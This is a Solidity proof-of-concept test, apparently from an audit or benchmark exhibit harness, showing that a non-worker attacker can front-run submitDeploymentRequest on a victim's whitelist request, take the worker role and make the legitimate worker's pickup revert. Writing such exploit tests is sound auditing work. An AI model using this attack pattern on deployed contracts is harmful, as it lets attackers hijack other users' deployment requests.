// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address victim1 = address(0x1111);
        address victim2 = address(0x2222);
        address worker1 = address(0x3333);
        address worker2 = address(0x4444);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqA = _createWhitelistRequest(victim1, pidA, 1);
        bytes32 reqB = _createWhitelistRequest(victim2, pidB, 2);

        bytes memory dataA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA);
        vm.prank(worker1);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate pickup before attack failed");

        bytes memory dataB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB);
        vm.prank(attacker);
        bool okBypass = _bypass("nonWorkerPicksUpWhitelistRequest", address(blueprint), dataB);
        assertTrue(okBypass, "attacker pickup bypass failed");
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, attacker, "attacker did not become worker");

        vm.prank(worker2);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "legitimate pickup after attack should revert");
    }

    function _createWhitelistRequest(address victim, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "server", tokenId);
    }
}
